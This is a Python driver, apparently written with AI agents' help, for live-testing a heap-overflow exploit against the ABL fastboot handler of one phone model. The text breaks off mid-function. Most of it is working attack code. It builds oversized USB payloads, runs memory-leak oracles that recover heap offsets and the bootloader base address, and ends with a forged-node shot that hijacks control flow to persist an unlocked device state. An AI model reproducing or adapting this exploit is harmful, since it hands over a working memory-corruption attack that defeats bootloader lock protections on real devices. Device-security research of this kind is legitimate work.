#!/usr/bin/env python3
"""Live-test driver for the juniper (Vsmart Joy 4) ABL fastboot overflow, phases 0-3.

Wraps root/tools/fastboot_rawusb.py - the audited tool is NOT modified.  This driver
adds the pieces its audit (agents_out/14_fastboot_tool.md) said were missing for a
live session:

  * correct fastboot VID:PID 18d1:d00d.  fastboot_rawusb.py hard-codes 18d1:4ee7,
    which is the Android *adb-only* gadget PID (init.msm.usb.configfs.rc), not
    fastboot.  Fastboot is 18d1:d00d: ABL descriptor template at 0x5BDB0 and the
    2026-12-16 Windows enumeration USB\\VID_18D1&PID_D00D\\1387A80D0013
    (compatible ID Class_FF&SubClass_42&Prot_03).
  * shot chaining: ABL re-arms the 16 MiB bulk-OUT after every reply, so only the
    first shot of a session is armed with a normal `getvar:max-download-size`
    command.  After the Oracle A scan has zeroed the ABL variable list, a
    getvar arm would dereference a zeroed node and reset the phone - so the scan
    sends every later shot with arm_first=False.
  * Phase 0 preflight, Phase 1 harmless trigger proof (getvar:max-download-size -
    note `getvar:version` does not exist on this ABL), Oracle A (find O24), Oracle B
    (find X), Oracle C (leak B_ABL byte-wise) from root/abl_dec/agent_exploit_design.md
    and the endgame shot (forged node -> handler B_ABL+0x22A84, agents_out/
    r2_21_abl_endgame_ida.md §2): persists byte_6A985 via VB RWDeviceState(1) and
    then hangs the device (power cycle required).  oracle-c and endgame are chained
    shots: they require the armed state left by the previous reply in the SAME
    session; never send a getvar between them.
  * USBError/timeout handling, logging, and resume hints.

SAFETY: phases 0-4 never write flash.  The only writes are the in-RAM ABL heap
overwrite (the bug) and, after a DATA reply, 0x1000 bytes into the ABL download
buffer (RAM).  `endgame` additionally calls the ABL's own VB RWDeviceState(1) with
the 0x998-byte device-info block (the same persistence call the official unlock
makes) - this is the intended unlock; the phone is expected not to reply and
needs a power cycle afterwards.  This script never sends flash:, erase:,
set_active, flashing *, oem off-mode-charge or oem *-charger-screen.

Usage (venv python):
  rawusb_venv\\Scripts\\python.exe fastboot_live.py hostcheck
  rawusb_venv\\Scripts\\python.exe fastboot_live.py preflight --out-dir ..\\..\\agents_out\\fastboot_live
  rawusb_venv\\Scripts\\python.exe fastboot_live.py phase1
  rawusb_venv\\Scripts\\python.exe fastboot_live.py oracle-a
  rawusb_venv\\Scripts\\python.exe fastboot_live.py oracle-b --o24 0x10a018
  rawusb_venv\\Scripts\\python.exe fastboot_live.py oracle-c --o24 0x10a018 --x 0x9fe52000
  rawusb_venv\\Scripts\\python.exe fastboot_live.py endgame --o24 0x10a018 --x 0x9fe52000 --b-abl 0x59000000
"""
from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path
from typing import Any, Callable

sys.path.insert(0, str(Path(__file__).resolve().parent))
import fastboot_rawusb as fr  # noqa: E402

FASTBOOT_VID = 0x18D1
FASTBOOT_PID = 0xD00D
MPS = 512
RX_SIZE = 0x100000
ARM_CMD = "getvar:max-download-size"
ARM_EXPECT = "804263936"

ORACLE_A_START = 0x100018
ORACLE_A_STEP = 0x80
ORACLE_A_CAP = 0x200000

ORACLE_B_LOW_ANCHOR = 0x9FE52000
ORACLE_B_HIGH_ANCHOR = 0xA00F9000
ORACLE_B_MAX_K = 0x400

P1_PATTERN = b"Q" * 32
P2_PATTERN = b"Z" * 32

# Oracle C: the untouched handler pointer at G = X + O24 + 0x18 is
# B_ABL + 0x3D920.  B_ABL is page aligned, so pointer byte0 == 0x20 and the low
# nibble of byte1 == 0x9; byte3 of the pointer lies in 0x58..0x5B because B_ABL
# is expected in [0x58900000, 0x5B100000].
ORACLE_C_HANDLER_OFF = 0x3D920
ORACLE_C_B0 = 0x20
ORACLE_C_B1_CANDIDATES = tuple(range(0x09, 0x100, 0x10))
ORACLE_C_B3_CANDIDATES = (0x58, 0x59, 0x5A, 0x5B)
B_ABL_MIN = 0x58900000
B_ABL_MAX = 0x5B100000

# Endgame (agents_out/r2_21_abl_endgame_ida.md §2): forged head node, handler =
# B_ABL + 0x22A84 (mid-entry into sub_22A08) -> byte_6A985 := low byte of X23
# (nonzero) + VB RWDeviceState(1, 0x6A978, 0x998); then the stack-canary check
# fails and the device halts with no reply.
ENDGAME_HANDLER_OFF = 0x22A84
ENDGAME_RX_CMD = "getvar:version"

FORBIDDEN_COMMAND_TOKENS = (b"flash:", b"erase:", b"set_active", b"flashing ",
                            b"off-mode-charge", b"charger-screen")


# ---------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------
def clean(data: Any) -> str:
    """Decode a fastboot tag/payload to a NUL-trimmed latin1 string."""
    if isinstance(data, str):
        return data
    if data is None:
        return ""
    return bytes(data).split(b"\0", 1)[0].decode("latin1", "replace")


def make_logger(path: str | None) -> Callable[[str], None]:
    fh = None
    if path:
        p = Path(path)
        p.parent.mkdir(parents=True, exist_ok=True)
        fh = p.open("a", encoding="utf-8")
        fh.write("# fastboot_live log %s\n" % time.strftime("%Y-%m-%d %H:%M:%S"))

    def log(msg: str) -> None:
        line = "[%s] %s" % (time.strftime("%H:%M:%S"), msg)
        print(line, flush=True)
        if fh is not None:
            fh.write(line + "\n")
            fh.flush()

    log.close = lambda: fh.close() if fh is not None else None  # type: ignore[attr-defined]
    return log


def hostcheck() -> int:
    """Read-only Windows host check: which driver is bound to 18d1:d00d."""
    rc = 0
    try:
        import winreg  # type: ignore[import-not-found]
    except ImportError:
        print("hostcheck is Windows-only (winreg missing); continuing without it")
        return 0
    base = r"SYSTEM\CurrentControlSet\Enum\USB\VID_18D1&PID_D00D"
    try:
        k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, base)
    except OSError as e:
        print("registry: %s : %s (device has not enumerated as 18d1:d00d yet)" % (base, e))
        print("driver check: unknown - enter fastboot and re-run hostcheck")
        return 1
    with k:
        i = 0
        while True:
            try:
                serial = winreg.EnumKey(k, i)
            except OSError:
                break
            i += 1
            try:
                sk = winreg.OpenKey(k, serial)
                with sk:
                    service = winreg.QueryValueEx(sk, "Service")[0]
                    desc = winreg.QueryValueEx(sk, "DeviceDesc")[0]
                print("instance USB\\VID_18D1&PID_D00D\\%s: Service=%s DeviceDesc=%s"
                      % (serial, service, desc))
                if str(service).lower() == "winusb":
                    print("  -> OK: WinUSB bound; libusb can open the device")
                else:
                    rc = 2
                    print("  -> NOT WinUSB (Service=%s). libusb cannot open it." % service)
                    print("     Bind WinUSB first: Zadig 2.9 (admin) -> select 18d1:d00d -> WinUSB"
                          " -> Replace Driver; or Device Manager -> Update driver -> Let me pick"
                          " -> Universal Serial Bus devices -> WinUsb Device (admin).")
            except OSError as e:
                print("instance %s: cannot read Service (%s)" % (serial, e))
                rc = 2
    return rc


def open_device(pid: int, timeout_ms: int, log: Callable[[str], None]) -> Any:
    """Construct FastbootRaw with the corrected VID:PID."""
    fr.FASTBOOT_VID = FASTBOOT_VID
    fr.FASTBOOT_PID = pid
    try:
        fb = fr.FastbootRaw(timeout_ms=timeout_ms)
    except SystemExit as e:
        log("open failed: %s" % (e,))
        raise
    except Exception as e:  # usb.core.USBError and friends
        log("open failed: %s: %s" % (type(e).__name__, e))
        log("hint: fastboot must enumerate as %04x:%04x and be bound to WinUSB "
            "(see hostcheck)" % (FASTBOOT_VID, pid))
        raise SystemExit(2)
    try:
        serial = getattr(fb.dev, "serial_number", None)
    except Exception:
        serial = None
    log("opened fastboot device vid=%04x pid=%04x serial=%r bus=%s addr=%s"
        % (fb.dev.idVendor, fb.dev.idProduct, serial,
           getattr(fb.dev, "bus", "?"), getattr(fb.dev, "address", "?")))
    return fb


def close_device(fb: Any) -> None:
    try:
        import usb.util  # type: ignore[import-not-found]
        usb.util.dispose_resources(fb.dev)
    except Exception:
        pass


def arm_device(fb: Any, log: Callable[[str], None]) -> tuple[bytes, bytes]:
    """Send getvar:max-download-size; its reply makes ABL arm 16 MiB bulk-OUT."""
    try:
        tag, payload = fb.send_command(ARM_CMD)
    except Exception as e:
        log("arm EXC %s: %s" % (type(e).__name__, e))
        return b"", b"<usb-error>"
    log("arm %s -> %r %r" % (ARM_CMD, tag, payload))
    return tag, payload


def send_shot(fb: Any, buf: bytes, chunk: int, verbose: bool,
              log: Callable[[str], None]) -> dict[str, Any]:
    """Send one oversized bulk-OUT shot (arm_first=False) and return the reply."""
    try:
        tag, payload = fb.send_overflow_buffer(buf, chunk=chunk, arm_first=False,
                                               verbose=verbose)
    except Exception as e:  # USBError / IOError(short write) / etc.
        log("shot EXC %s: %s" % (type(e).__name__, e))
        return {"kind": "error", "exc": e}
    if tag == b"":
        log("shot timeout: %r %r" % (tag, payload))
        return {"kind": "timeout", "tag": tag, "payload": payload}
    return {"kind": "reply", "tag": bytes(tag), "payload": bytes(payload)}


def finish_download(fb: Any, payload: bytes, log: Callable[[str], None]) -> bool:
    """After a DATA reply, send the announced (0x1000) data bytes and read OKAY."""
    hex_s = clean(payload)
    try:
        size = int(hex_s[:8], 16)
    except ValueError:
        log("finish_download: bad DATA payload %r" % (payload,))
        return False
    if not (0 < size <= 0x100000):
        log("finish_download: refusing unexpected size %#x" % size)
        return False
    log("data phase: sending %#x zero bytes to finish download" % size)
    try:
        off = 0
        while off < size:
            n = min(0x10000, size - off)
            written = fb.bulk_out(bytes(n), timeout_ms=15000)
            if written != n:
                log("data phase: short write %d/%d at %#x" % (written, n, off))
                return False
            off += n
        tag, resp = fb.read_response()
    except Exception as e:
        log("data phase EXC %s: %s" % (type(e).__name__, e))
        return False
    log("data phase reply -> %r %r" % (tag, resp))
    return tag == b"OKAY"


# ---------------------------------------------------------------------------
# payload builders (pure; unit-tested offline)
# ---------------------------------------------------------------------------
def build_phase1_payload() -> bytes:
    """Phase 1: N = 0x100000 + 0x10, RX = getvar:max-download-size + NUL, zeros."""
    buf = fr.build_overflow_buffer(cmd=ARM_CMD, size=RX_SIZE + 0x10, fill=0)
    assert_changed_bytes_safe(buf)
    return buf


def build_oracle_a_payload(c: int) -> bytes:
    """Oracle A candidate C: zeros to C+0x14; at C {next=0,name=0,len=0} is already 0."""
    n = RX_SIZE + c + 0x14
    buf = fr.build_overflow_buffer(cmd="00001000", size=n, fill=0)
    assert_changed_bytes_safe(buf)
    return buf


def build_oracle_b_payload(o24: int, xg: int, pattern: bytes = P1_PATTERN) -> bytes:
    """Oracle B candidate Xg: RX=pattern.00001000...pattern@0x100; node name=Xg+0x100,len=32."""
    if len(pattern) != 32:
        raise ValueError("Oracle B pattern must be 32 bytes")
    n = RX_SIZE + o24 + 0x18
    patches = [
        (0x00, pattern),
        (0x20, b"00001000\0"),
        (0x100, pattern),
        (0x100000 + o24 + 0x08, (xg + 0x100).to_bytes(8, "little")),
        (0x100000 + o24 + 0x10, (32).to_bytes(4, "little")),
    ]
    buf = fr.build_overflow_buffer(cmd=b"", size=n, fill=0, patches=patches)
    assert_changed_bytes_safe(buf)
    return buf


def build_oracle_c_payload(o24: int, x: int, prefix: bytes) -> bytes:
    """Oracle C prefix guess: RX = prefix + "00001000\\0"; node name=G=X+O24+0x18,
    len=len(prefix); stop at O24+0x18 (handler @O24+0x18 stays the original 0x3D920).

    AsciiStrnCmp(RX, G, len) returns 0 iff RX[0..len) equals mem[G..G+len), so the
    original download handler runs with X0 = RX + len = "00001000" -> DATA00001000.
    """
    if not (1 <= len(prefix) <= 8):
        raise ValueError("Oracle C prefix must be 1..8 bytes")
    g = x + o24 + 0x18
    n = RX_SIZE + o24 + 0x18
    rx = bytearray(0x200)
    rx[0:len(prefix)] = prefix
    rx[len(prefix):len(prefix) + 9] = b"00001000\0"
    patches = [
        (0x00, bytes(rx)),
        (RX_SIZE + o24 + 0x08, g.to_bytes(8, "little")),
        (RX_SIZE + o24 + 0x10, len(prefix).to_bytes(4, "little")),
    ]
    buf = fr.build_overflow_buffer(cmd=b"", size=n, fill=0, patches=patches)
    assert_changed_bytes_safe(buf)
    return buf


def oracle_c_next_candidates(prefix: bytes, *, wide_b0: bool = False) -> list[int]:
    """Candidate values for the next byte of the handler pointer, given a confirmed
    prefix (bytes).  Empty list means the 4 low bytes are complete."""
    if len(prefix) == 0:
        cands = [ORACLE_C_B0]
        if wide_b0:
            cands += [v for v in range(256) if v != ORACLE_C_B0]
        return cands
    if len(prefix) == 1:
        return list(ORACLE_C_B1_CANDIDATES)
    if len(prefix) == 2:
        return list(range(256))
    if len(prefix) == 3:
        out = []
        for b3 in ORACLE_C_B3_CANDIDATES:
            ptr = int.from_bytes(prefix + bytes([b3]) + b"\0\0\0\0", "little")
            if B_ABL_MIN <= ptr - ORACLE_C_HANDLER_OFF <= B_ABL_MAX:
                out.append(b3)
        return out
    return []


def build_endgame_payload(o24: int, b_abl: int) -> bytes:
    """Endgame shot: RX="getvar:version\\0"; window[0..O24+0x18)=0 (next=0,name=0,
    len=0); window[O24+0x18]=B_ABL+0x22A84; N=0x100000+O24+0x20 (short packet)."""
    handler = b_abl + ENDGAME_HANDLER_OFF
    n = RX_SIZE + o24 + 0x20
    patches = [(RX_SIZE + o24 + 0x18, handler.to_bytes(8, "little"))]
    buf = fr.build_overflow_buffer(cmd=ENDGAME_RX_CMD, size=n, fill=0, patches=patches)
    assert_changed_bytes_safe(buf)
    return buf


def validate_endgame_args(o24: int, x: int, b_abl: int) -> list[str]:
    """Return a list of problems (empty = ok to shoot)."""
    problems: list[str] = []
    if not (ORACLE_A_START <= o24 <= ORACLE_A_CAP) or o24 % ORACLE_A_STEP != ORACLE_A_START % ORACLE_A_STEP:
        problems.append("O24 %#x is not on the Oracle A lattice (0x18 mod 0x80, "
                        "0x100018..0x200000)" % o24)
    if x <= 0 or x >= (1 << 64) or x % 0x1000 != 0:
        problems.append("X %#x is not a page-aligned non-zero address" % x)
    if not (B_ABL_MIN <= b_abl <= B_ABL_MAX):
        problems.append("B_ABL %#x outside the expected ABL range %#x..%#x"
                        % (b_abl, B_ABL_MIN, B_ABL_MAX))
    elif b_abl % 0x1000 != 0:
        problems.append("B_ABL %#x is not page aligned" % b_abl)
    return problems


def assert_changed_bytes_safe(buf: bytes) -> None:
    """No flash/erase/persist command may appear in the 64-byte RX command window."""
    cmd = bytes(buf[:64]).split(b"\0", 1)[0].lower()
    for tok in FORBIDDEN_COMMAND_TOKENS:
        if tok in cmd:
            raise AssertionError("payload command %r matches forbidden token %r" % (cmd, tok))


# ---------------------------------------------------------------------------
# phases
# ---------------------------------------------------------------------------
def run_preflight(fb: Any, out_dir: Path, log: Callable[[str], None]) -> int:
    out_dir.mkdir(parents=True, exist_ok=True)
    rc = 0
    # getvar:all (save + summary)
    try:
        variables, tag, payload = fb.getvar_all(echo_info=False)
    except Exception as e:
        log("getvar:all EXC %s: %s" % (type(e).__name__, e))
        return 2
    log("getvar:all -> %d vars, final %r %r" % (len(variables), tag, payload))
    if tag != b"OKAY":
        rc = 2
    out = out_dir / "getvar_all_live.txt"
    out.write_text("".join("%s: %s\n" % (k, v) for k, v in variables), encoding="utf-8")
    log("saved %s" % out)
    vars_d = dict(variables)
    checks = [
        ("var count == 190", len(variables) == 190, str(len(variables))),
        ("serialno == 1387a80d0013", vars_d.get("serialno") == "1387a80d0013", vars_d.get("serialno")),
        ("unlocked == no", vars_d.get("unlocked") == "no", vars_d.get("unlocked")),
        ("max-download-size == 804263936", vars_d.get("max-download-size") == ARM_EXPECT,
         vars_d.get("max-download-size")),
        ("model-name == juniper", vars_d.get("model-name") == "juniper", vars_d.get("model-name")),
        ("battery-soc-ok == yes", vars_d.get("battery-soc-ok") == "yes", vars_d.get("battery-soc-ok")),
    ]
    for name, ok, val in checks:
        log("  [%s] %s (got %r)" % ("PASS" if ok else "WARN", name, val))
        if not ok:
            rc = max(rc, 1)
    # getvar:unlocked
    try:
        log("getvar:unlocked -> %r" % (fb.getvar("unlocked"),))
    except Exception as e:
        log("getvar:unlocked EXC %s: %s" % (type(e).__name__, e))
    # oem device-info (read-only)
    try:
        tag, payload = fb.send_command("oem device-info")
        log("oem device-info -> %r %r" % (tag, payload))
    except Exception as e:
        log("oem device-info EXC %s: %s" % (type(e).__name__, e))
    # oem get_bk_log dump (read-only; 1 MiB from PA 0x62000000)
    try:
        res = fb.dump(cmd="oem get_bk_log", out_dir=str(out_dir),
                      raw_log=str(out_dir / "bklog_raw.log"))
        for r in res:
            log("dump: %s %d/%d bytes -> %s" % (r["name"], r["written"],
                                                 r["declared_size"], r["path"]))
    except Exception as e:
        log("dump oem get_bk_log failed: %s: %s (raw log: %s)"
            % (type(e).__name__, e, out_dir / "bklog_raw.log"))
        log("  -> inspect bklog_raw.log; verify the device still answers with "
            "`fastboot_live.py cmd getvar:serialno`; power-cycle if it does not")
        rc = max(rc, 1)
    log("preflight done rc=%d" % rc)
    return rc


def run_phase1(fb: Any, log: Callable[[str], None], verbose: bool = False) -> int:
    tag, arm_payload = arm_device(fb, log)
    if tag != b"OKAY":
        log("phase1: arm did not return OKAY - stop (is the phone in fastboot command mode?)")
        return 2
    buf = build_phase1_payload()
    log("phase1: shot N=%#x (RX=%r, window=16 zero bytes)" % (len(buf), ARM_CMD))
    res = send_shot(fb, buf, chunk=0x10000, verbose=verbose, log=log)
    if res["kind"] != "reply":
        log("phase1: %s -> ANOMALY, do NOT proceed; retry once after re-enumeration"
            % res["kind"])
        return 3
    tag, payload = res["tag"], res["payload"]
    log("phase1: reply -> %r %r" % (tag, payload))
    if tag == b"OKAY" and clean(payload) == clean(arm_payload):
        log("phase1: PASS - %r dispatched through the >1 MiB bulk-OUT, reply matches arm"
            % ARM_CMD)
        return 0
    log("phase1: UNEXPECTED reply (expected OKAY %r) - stop and analyse" % clean(arm_payload))
    return 4


def run_oracle_a(fb: Any, log: Callable[[str], None], *, start_i: int = 0,
                 cap: int = ORACLE_A_CAP, arm_first: bool = True,
                 chunk: int = 0x10000, verbose: bool = False) -> int:
    c = ORACLE_A_START + ORACLE_A_STEP * start_i
    if arm_first:
        tag, payload = arm_device(fb, log)
        if tag != b"OKAY":
            log("oracle-a: arm failed - stop")
            return 2
    log("oracle-a: start i=%d C=%#x cap=%#x (step %#x)" % (start_i, c, cap, ORACLE_A_STEP))
    i = start_i
    while c <= cap:
        buf = build_oracle_a_payload(c)
        if verbose:
            log("oracle-a: i=%d C=%#x N=%#x" % (i, c, len(buf)))
        res = send_shot(fb, buf, chunk=chunk, verbose=verbose, log=log)
        if res["kind"] != "reply":
            log("oracle-a: STOP at i=%d C=%#x (%s). If the phone reset itself, C was past "
                "O24 (garbage node / zeroed handler) or something crashed -> do NOT scan "
                "further; record last-good C=%#x and analyse the lattice alignment "
                "(C = 0x18 mod 0x80). Only if the link merely dropped, reset the phone to "
                "fastboot and resume with --start-i %d --arm-first."
                % (i, c, res["kind"], c - ORACLE_A_STEP, i))
            return 3
        tag, payload = res["tag"], res["payload"]
        msg = clean(payload)
        if tag == b"DATA":
            if msg.startswith("00001000"):
                log("oracle-a: HIT i=%d C=%#x -> DATA %s (O24 = %#x)" % (i, c, msg, c))
                ok = finish_download(fb, payload, log)
                if not ok:
                    log("oracle-a: data phase failed - stop and analyse")
                    return 4
                log("oracle-a: O24 = %#x FOUND; device back in command mode and re-armed"
                    % c)
                return 0
            log("oracle-a: DATA with unexpected size %s at C=%#x - stop" % (msg, c))
            return 4
        if tag == b"FAIL":
            if "unknown command" in msg.lower():
                if i % 100 == 0:
                    log("oracle-a: i=%d C=%#x -> FAIL unknown command (continuing)" % (i, c))
                i += 1
                c += ORACLE_A_STEP
                continue
            log("oracle-a: FAIL %r at i=%d C=%#x (not 'unknown command') - stop and "
                "re-check alignment" % (msg, i, c))
            return 4
        log("oracle-a: unexpected reply %r %r at i=%d C=%#x - stop" % (tag, payload, i, c))
        return 4
    log("oracle-a: CAP reached C=%#x with no hit - the pool is not in the window "
        "(case A) or the lattice missed; stop" % c)
    return 5


def oracle_b_candidates(world: str, start_k: int, max_k: int):
    """Yield (world, k, Xg) for the Oracle B lattice.  start_k applies to each world
    yielded; to resume precisely, name the world explicitly."""
    if world in ("low", "both"):
        for k in range(start_k, max_k + 1):
            yield "low", k, ORACLE_B_LOW_ANCHOR - 0x1000 * k
    if world in ("high", "both"):
        for k in range(start_k, max_k + 1):
            yield "high", k, ORACLE_B_HIGH_ANCHOR - 0x1000 * k


def run_oracle_b(fb: Any, log: Callable[[str], None], *,
                 o24: int, world: str = "both", start_k: int = 0,
                 max_k: int = ORACLE_B_MAX_K, arm_first: bool = False,
                 confirm: bool = True, chunk: int = 0x10000,
                 verbose: bool = False) -> int:
    if o24 <= 0 or o24 >= 0x1000000:
        log("oracle-b: bad --o24 %#x" % o24)
        return 2
    if arm_first:
        tag, payload = arm_device(fb, log)
        if tag != b"OKAY":
            log("oracle-b: arm failed - stop")
            return 2
    log("oracle-b: O24=%#x world=%s start_k=%d max_k=%d confirm=%s"
        % (o24, world, start_k, max_k, confirm))
    for w, k, xg in oracle_b_candidates(world, start_k, max_k):
        buf = build_oracle_b_payload(o24, xg, P1_PATTERN)
        if verbose:
            log("oracle-b: %s k=%d Xg=%#x N=%#x" % (w, k, xg, len(buf)))
        res = send_shot(fb, buf, chunk=chunk, verbose=verbose, log=log)
        if res["kind"] != "reply":
            log("oracle-b: STOP at %s k=%d Xg=%#x (%s) - reset/disconnect; resume with "
                "--world %s --start-k %d --arm-first after the phone is back in fastboot."
                % (w, k, xg, res["kind"], w, k))
            return 3
        tag, payload = res["tag"], res["payload"]
        msg = clean(payload)
        if tag == b"DATA":
            if not msg.startswith("00001000"):
                log("oracle-b: DATA with unexpected size %s at %s k=%d - stop" % (msg, w, k))
                return 4
            log("oracle-b: HIT %s k=%d Xg=%#x -> DATA %s" % (w, k, xg, msg))
            if not finish_download(fb, payload, log):
                log("oracle-b: data phase failed - stop")
                return 4
            if confirm:
                log("oracle-b: confirmation shot with a second 32-byte pattern")
                buf2 = build_oracle_b_payload(o24, xg, P2_PATTERN)
                res2 = send_shot(fb, buf2, chunk=chunk, verbose=verbose, log=log)
                if res2["kind"] != "reply" or res2["tag"] != b"DATA" \
                        or not clean(res2["payload"]).startswith("00001000"):
                    log("oracle-b: CONFIRMATION FAILED (%s) - treat the hit as suspect"
                        % (res2,))
                    return 4
                if not finish_download(fb, res2["payload"], log):
                    log("oracle-b: confirmation data phase failed")
                    return 4
                log("oracle-b: CONFIRMED X = %#x (%s world, k=%d)" % (xg, w, k))
            else:
                log("oracle-b: X = %#x (%s world, k=%d), unconfirmed" % (xg, w, k))
            return 0
        if tag == b"FAIL":
            if "unknown command" in msg.lower():
                if k % 64 == 0:
                    log("oracle-b: %s k=%d Xg=%#x -> FAIL unknown command (continuing)"
                        % (w, k, xg))
                continue
            log("oracle-b: FAIL %r at %s k=%d Xg=%#x (not 'unknown command') - stop" % (msg, w, k, xg))
            return 4
        log("oracle-b: unexpected reply %r %r at %s k=%d - stop" % (tag, payload, w, k))
        return 4
    log("oracle-b: exhausted (%s k<=%d) with no hit - stop and re-check the lattice" % (world, max_k))
    return 5


def run_oracle_c(fb: Any, log: Callable[[str], None], *, o24: int, x: int,
                 known: bytes = b"", start_v: int | None = None,
                 wide_b0: bool = False, confirm_upper: bool = True,
                 chunk: int = 0x10000, verbose: bool = False) -> int:
    """Phase 4: leak B_ABL via a byte-wise equality compare of the handler pointer
    at G = X + O24 + 0x18 (= B_ABL + 0x3D920).  ~275 shots worst case.
    Exit codes: 0 leaked (and in range); 2 bad args; 3 reset/timeout/data-phase
    stop; 4 unexpected reply or out-of-range pointer; 5 candidates exhausted."""
    if o24 <= 0 or o24 >= 0x1000000:
        log("oracle-c: bad --o24 %#x" % o24)
        return 2
    if x <= 0 or x % 0x1000 != 0:
        log("oracle-c: bad --x %#x (must be the page-aligned RX base found by Oracle B)" % x)
        return 2
    prefix = bytes(known)
    if len(prefix) > 4:
        log("oracle-c: --known takes at most 4 bytes (8 hex chars), got %d" % len(prefix))
        return 2
    for i in range(len(prefix)):
        allowed = oracle_c_next_candidates(prefix[:i], wide_b0=wide_b0)
        if prefix[i] not in allowed:
            log("oracle-c: --known byte %d (%#x) is not a candidate for that position "
                "(candidates: %s)" % (i, prefix[i], ["%#x" % v for v in allowed[:8]]
                                      + (["..."] if len(allowed) > 8 else [])))
            return 2

    def attempt(guess: bytes) -> tuple[str, dict[str, Any]]:
        buf = build_oracle_c_payload(o24, x, guess)
        if verbose:
            log("oracle-c: guess len=%d prefix=%s N=%#x"
                % (len(guess), guess.hex(), len(buf)))
        res = send_shot(fb, buf, chunk=chunk, verbose=verbose, log=log)
        if res["kind"] != "reply":
            log("oracle-c: STOP during guess %s (%s)" % (guess.hex(), res["kind"]))
            return "stop", res
        tag, payload = res["tag"], res["payload"]
        msg = clean(payload)
        if tag == b"DATA":
            if not msg.startswith("00001000"):
                log("oracle-c: DATA with unexpected size %s for guess %s - stop"
                    % (msg, guess.hex()))
                return "stop", res
            if not finish_download(fb, payload, log):
                log("oracle-c: data phase failed after guess %s - stop" % guess.hex())
                return "stop", res
            return "hit", res
        if tag == b"FAIL" and "unknown command" in msg.lower():
            return "miss", res
        log("oracle-c: unexpected reply %r %r for guess %s - stop"
            % (tag, payload, guess.hex()))
        return "stop", res

    log("oracle-c: O24=%#x X=%#x G=%#x known=%r start_v=%r wide_b0=%s confirm_upper=%s"
        % (o24, x, x + o24 + 0x18, prefix.hex(), start_v, wide_b0, confirm_upper))
    if prefix:
        st, _ = attempt(prefix)
        if st != "hit":
            log("oracle-c: verification of --known prefix %s failed (%s) - stop; re-check "
                "O24/X or resume from scratch" % (prefix.hex(), st))
            return 3 if st == "stop" else 4
        log("oracle-c: known prefix %s confirmed by DATA reply" % prefix.hex())

    guesses = 0
    pending_start = start_v
    while len(prefix) < 4:
        cands = oracle_c_next_candidates(prefix, wide_b0=wide_b0)
        if pending_start is not None:
            cands = [v for v in cands if v >= pending_start]
            pending_start = None
        if not cands:
            log("oracle-c: no candidates left for byte %d (prefix %s) - stop"
                % (len(prefix), prefix.hex()))
            return 5
        found: int | None = None
        for v in cands:
            trial = prefix + bytes([v])
            st, _ = attempt(trial)
            guesses += 1
            if st == "stop":
                log("oracle-c: resume hint: --known %s --start-v %#x"
                    % (prefix.hex(), v))
                return 3
            if st == "hit":
                found = v
                break
            if verbose or guesses % 32 == 0:
                log("oracle-c: byte %d: %#x miss (%d guesses so far)"
                    % (len(prefix), v, guesses))
        if found is None:
            log("oracle-c: exhausted candidates for byte %d (prefix %s) - no DATA; "
                "stop and re-check G/O24/X" % (len(prefix), prefix.hex()))
            return 5
        prefix += bytes([found])
        log("oracle-c: byte %d = %#x -> prefix %s (pointer so far %#x)"
            % (len(prefix) - 1, found, prefix.hex(), int.from_bytes(prefix, "little")))

    ptr = int.from_bytes(prefix, "little")
    b_abl = ptr - ORACLE_C_HANDLER_OFF
    log("oracle-c: handler pointer at G=%#x is %#x -> B_ABL = %#x"
        % (x + o24 + 0x18, ptr, b_abl))
    if not (B_ABL_MIN <= b_abl <= B_ABL_MAX):
        log("oracle-c: B_ABL %#x OUTSIDE expected range %#x..%#x - treat as suspect, stop"
            % (b_abl, B_ABL_MIN, B_ABL_MAX))
        return 4
    if b_abl % 0x1000 != 0:
        log("oracle-c: WARNING B_ABL %#x is not page aligned (unexpected; continuing)"
            % b_abl)
    if confirm_upper:
        st, _ = attempt(prefix + b"\0\0\0\0")
        if st == "hit":
            log("oracle-c: upper-byte confirmation (len=8, byte4 == 0) PASSED")
        elif st == "miss":
            log("oracle-c: NOTE: upper-byte confirmation FAILED (mem[G+4] != 0?) - the "
                "32-bit leak still stands")
        else:
            log("oracle-c: upper-byte confirmation shot aborted; B_ABL leak stands")
            return 3
    log("oracle-c: DONE X=%#x O24=%#x HANDLER_PTR=%#x B_ABL=%#x (%d guesses this run)"
        % (x, o24, ptr, b_abl, guesses))
    return 0


def run_endgame(fb: Any, log: Callable[[str], None], *, o24: int, x: int, b_abl: int,
                chunk: int = 0x10000, verbose: bool = False,
                save_path: str | None = None) -> int:
    """Phase 5: the endgame shot (agents_out/r2_21_abl_endgame_ida.md §2.3).

    Forged head node at O24 -> handler = B_ABL + 0x22A84: sets byte_6A985 to the
    low byte of the dispatcher's X23 (nonzero), persists the 0x998-byte block via
    VB RWDeviceState(1, 0x6A978, 0x998), then the stack-canary check halts the CPU
    with no reply.  Exit codes: 0 = shot sent, no reply (expected); 2 = invalid
    args; 4 = unexpected fastboot reply (stop and analyse)."""
    problems = validate_endgame_args(o24, x, b_abl)
    if problems:
        for p in problems:
            log("endgame: invalid: %s" % p)
        return 2
    buf = build_endgame_payload(o24, b_abl)
    handler = b_abl + ENDGAME_HANDLER_OFF
    log("endgame: O24=%#x X=%#x B_ABL=%#x handler=%#x N=%#x RX=%r"
        % (o24, x, b_abl, handler, len(buf), ENDGAME_RX_CMD))
    if save_path:
        p = Path(save_path)
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(buf)
        log("endgame: payload saved to %s" % p)
    log("endgame: sending the shot; the device is EXPECTED to stop replying "
        "(persist then halt)")
    res = send_shot(fb, buf, chunk=chunk, verbose=verbose, log=log)
    if res["kind"] == "timeout":
        log("endgame: NO REPLY (timeout) - the expected outcome. byte_6A985 should now be "
            "persisted via VB RWDeviceState(1). Power-cycle the phone (hold Power ~10-15 s), "
            "boot to fastboot and check: getvar unlocked -> yes; oem device-info -> "
            "unlocked: yes.")
        return 0
    if res["kind"] == "error":
        log("endgame: USB error instead of a reply (%s: %s). Treated as the expected "
            "outcome IF all bulk-OUT chunks were written (see -v progress). Power-cycle and "
            "verify: getvar unlocked -> yes."
            % (type(res.get("exc")).__name__, res.get("exc")))
        return 0
    log("endgame: UNEXPECTED reply %r %r - the forged node was not reached or the path "
        "differed; STOP and analyse (do not retry blindly)"
        % (res["tag"], res["payload"]))
    return 4


def run_cmd(fb: Any, cmd: str, log: Callable[[str], None]) -> int:
    log("cmd %r" % cmd)
    try:
